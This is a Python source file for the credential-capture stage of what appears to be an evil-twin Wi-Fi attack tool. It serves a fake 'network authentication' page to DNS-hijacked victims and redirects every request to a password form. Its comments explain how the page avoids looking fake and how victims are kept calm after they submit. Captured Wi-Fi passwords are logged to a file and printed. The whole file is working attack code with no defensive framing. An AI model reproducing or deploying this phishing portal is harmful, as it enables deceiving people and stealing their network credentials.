"""
captive_portal.py — Phase 6: HTTP captive portal for credential capture.

dnsmasq (from Phase 4) already redirects every DNS query to our AP_IP, so
whichever URL the victim's browser tries to load, it lands here. We serve a
fake "re-authentication required" page that prompts for the network password,
then store whatever they type.

Why HTTP only (no HTTPS): most OSes do their captive-portal detection over
HTTP — Android hits http://connectivitycheck.gstatic.com/generate_204, Apple
hits http://captive.apple.com/, Windows hits http://www.msftconnecttest.com/
ncsi.txt. When those probes return our HTML instead of the expected response,
the OS pops up a captive-portal browser pointed at us. The victim sees the
prompt as if their network is asking them to re-auth.
"""

import html
import logging
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Callable, Optional

log = logging.getLogger("scanner")


def _portal_html(ssid: str, status_message: str = "") -> str:
    """Render the credential-capture page.

    Kept deliberately generic-corporate so it doesn't trip "this looks fake"
    instincts. SSID is interpolated to make it feel network-specific.
    """
    safe_ssid = html.escape(ssid, quote=True)
    msg_html = (
        f'<p class="msg">{html.escape(status_message, quote=True)}</p>'
        if status_message else ""
    )
    return f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Network Authentication Required</title>
<style>
  body {{ font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif;
         background: #f0f2f5; margin: 0; padding: 40px 20px; }}
  .card {{ max-width: 420px; margin: 40px auto; background: #fff; border-radius: 8px;
           box-shadow: 0 2px 8px rgba(0,0,0,0.08); padding: 32px; }}
  h1 {{ margin: 0 0 8px; font-size: 22px; color: #1a1a1a; }}
  .sub {{ color: #555; font-size: 14px; margin: 0 0 24px; }}
  .ssid {{ font-weight: 600; color: #0078d4; }}
  label {{ display: block; font-size: 13px; color: #333; margin: 14px 0 6px; }}
  input {{ width: 100%; padding: 11px 12px; border: 1px solid #ccc; border-radius: 5px;
           font-size: 15px; box-sizing: border-box; }}
  button {{ width: 100%; margin-top: 22px; padding: 12px; background: #0078d4;
            color: #fff; border: 0; border-radius: 5px; font-size: 16px;
            font-weight: 500; cursor: pointer; }}
  button:hover {{ background: #006abf; }}
  .msg {{ color: #c0392b; font-size: 13px; margin: 0 0 16px; }}
  .footer {{ text-align: center; color: #888; font-size: 12px; margin-top: 18px; }}
</style>
</head>
<body>
  <div class="card">
    <h1>Network Authentication</h1>
    <p class="sub">Your session has expired. Please re-enter the password for
       <span class="ssid">{safe_ssid}</span> to continue.</p>
    {msg_html}
    <form method="POST" action="/login">
      <label for="username">Username (optional)</label>
      <input id="username" name="username" type="text" autocomplete="username">
      <label for="password">Wi-Fi Password</label>
      <input id="password" name="password" type="password" required autocomplete="current-password">
      <button type="submit">Connect</button>
    </form>
    <p class="footer">Secure network gateway</p>
  </div>
</body>
</html>"""


class _PortalHandler(BaseHTTPRequestHandler):
    """Per-request handler. Reads `portal` from a class attribute set on start()."""

    portal: "Optional[CaptivePortal]" = None

    # --- response helpers ------------------------------------------------------

    # The one path that actually serves the credential form. Every other GET
    # is bounced here so the address bar shows a coherent URL.
    LOGIN_PATH = "/login"
    # Gateway IP — must match DnsmasqService.AP_IP. We redirect to this
    # absolutely so the address bar shows `http://192.168.50.1/login` rather
    # than `http://google.com/login` (which is what a relative redirect leaves
    # behind when DNS-hijacked traffic comes in with the original Host header).
    GATEWAY_IP = "192.168.50.1"

    def _send_html(self, status: int, body_html: str) -> None:
        # Parameter is `body_html` (not `html`) so it doesn't shadow the
        # top-of-file `import html` we use for escaping.
        body = body_html.encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        # Tell OSes' captive-portal detectors that we ARE a portal (RFC 8908 hint).
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _send_redirect(self, location: str) -> None:
        """302 to `location`. Triggers OS captive-portal detection just as well
        as serving HTML, but keeps the victim's address bar honest about
        which URL is actually showing the form."""
        self.send_response(302)
        self.send_header("Location", location)
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    # --- HTTP verbs ------------------------------------------------------------

    def do_GET(self) -> None:
        # /login serves the form. Everything else (incl. OS probe URLs like
        # /generate_204, /hotspot-detect.html, /ncsi.txt, and any site the
        # victim tries to browse — example.com, neverssl.com, etc.) gets a
        # 302 to the gateway. Absolute redirect strips off the original Host,
        # so the address bar honestly shows the captive portal IP after the
        # bounce, not whatever the victim typed.
        path = self.path.split("?", 1)[0]
        if path == self.LOGIN_PATH:
            self._send_html(200, _portal_html(self.portal.ssid))
        else:
            self._send_redirect(f"http://{self.GATEWAY_IP}{self.LOGIN_PATH}")

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", "0") or "0")
        raw = self.rfile.read(length).decode("utf-8", errors="ignore")
        form = urllib.parse.parse_qs(raw)
        username = (form.get("username") or [""])[0]
        password = (form.get("password") or [""])[0]
        client_ip = self.client_address[0]

        self.portal.record_credentials(username, password, client_ip)

        # Don't bounce them straight back to the form — show a "connecting" page
        # so they don't immediately suspect anything. The portal stays up so any
        # follow-up navigation still hits us.
        safe_ssid = html.escape(self.portal.ssid, quote=True)
        # Don't auto-refresh — once we have creds, the attack is done. Leave
        # the victim on a calm "connecting" page so they don't immediately
        # poke around and notice things look off.
        self._send_html(200, f"""<!DOCTYPE html>
<html><head><title>Connecting...</title>
<style>body{{font-family:sans-serif;text-align:center;padding:80px}}</style>
</head><body>
<h2>Connecting to {safe_ssid}...</h2>
<p>Please wait while your connection is established.</p>
</body></html>""")

    def log_message(self, fmt: str, *args) -> None:
        # Re-route stdlib http.server's print() logging into our logger.
        log.debug(f"portal: {fmt % args}")


class CaptivePortal:
    """Background HTTP server that serves the credential-capture page."""

    BIND_HOST = "0.0.0.0"
    BIND_PORT = 80
    CREDENTIALS_FILE = "captured_credentials.txt"

    def __init__(
        self,
        ssid: str,
        on_capture: Optional[Callable[[str, str, str], None]] = None,
    ):
        self.ssid = ssid
        # Callback fires when creds come in — Scanner uses it to flag success
        # and (optionally) trigger early shutdown.
        self.on_capture = on_capture

        self._server: Optional[HTTPServer] = None
        self._thread: Optional[threading.Thread] = None
        self._captured_event = threading.Event()
        self._captured_creds: Optional[dict] = None

    # --- credentials handling --------------------------------------------------

    def record_credentials(self, username: str, password: str, client_ip: str) -> None:
        """Persist and announce a captured submission."""
        ts = time.time()
        line = f"{ts}\t{client_ip}\t{self.ssid}\t{username}\t{password}\n"
        # Append, never overwrite — preserve history across multiple victims.
        with open(self.CREDENTIALS_FILE, "a") as f:
            f.write(line)

        # Loud capture banner — bypasses logger so it always stands out.
        print()
        print("  ╔══════════════════════════════════════════════╗")
        print("  ║          CREDENTIALS CAPTURED                ║")
        print("  ╚══════════════════════════════════════════════╝")
        print(f"    Time     : {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime(ts))}")
        print(f"    Source IP: {client_ip}")
        print(f"    SSID     : {self.ssid}")
        print(f"    Username : {username or '(blank)'}")
        print(f"    Password : {password}")
        print(f"    Saved to : {self.CREDENTIALS_FILE}")
        print()
        log.debug(f"credentials captured from {client_ip}: {username!r}/{password!r}")

        self._captured_creds = {
            "ts": ts, "client_ip": client_ip, "ssid": self.ssid,
            "username": username, "password": password,
        }
        self._captured_event.set()

        if self.on_capture:
            try:
                self.on_capture(username, password, client_ip)
            except Exception as e:
                log.debug(f"on_capture callback raised: {e}")

    @property
    def captured(self) -> bool:
        return self._captured_event.is_set()

    def wait_for_capture(self, timeout: Optional[float] = None) -> bool:
        """Block until creds arrive (or timeout). Returns True if captured."""
        return self._captured_event.wait(timeout=timeout)

    # --- lifecycle -------------------------------------------------------------

    def start(self) -> bool:
        _PortalHandler.portal = self
        try:
            self._server = HTTPServer((self.BIND_HOST, self.BIND_PORT), _PortalHandler)
        except PermissionError:
            log.error(f"Cannot bind port {self.BIND_PORT} — run as root.")
            return False
        except OSError as e:
            log.error(f"Cannot bind {self.BIND_HOST}:{self.BIND_PORT}: {e}")
            return False

        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        log.debug(f"captive portal listening on http://{self.BIND_HOST}:{self.BIND_PORT}")
        return True

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None

    def __enter__(self) -> "CaptivePortal":
        if not self.start():
            raise RuntimeError("Failed to start captive portal")
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.stop()
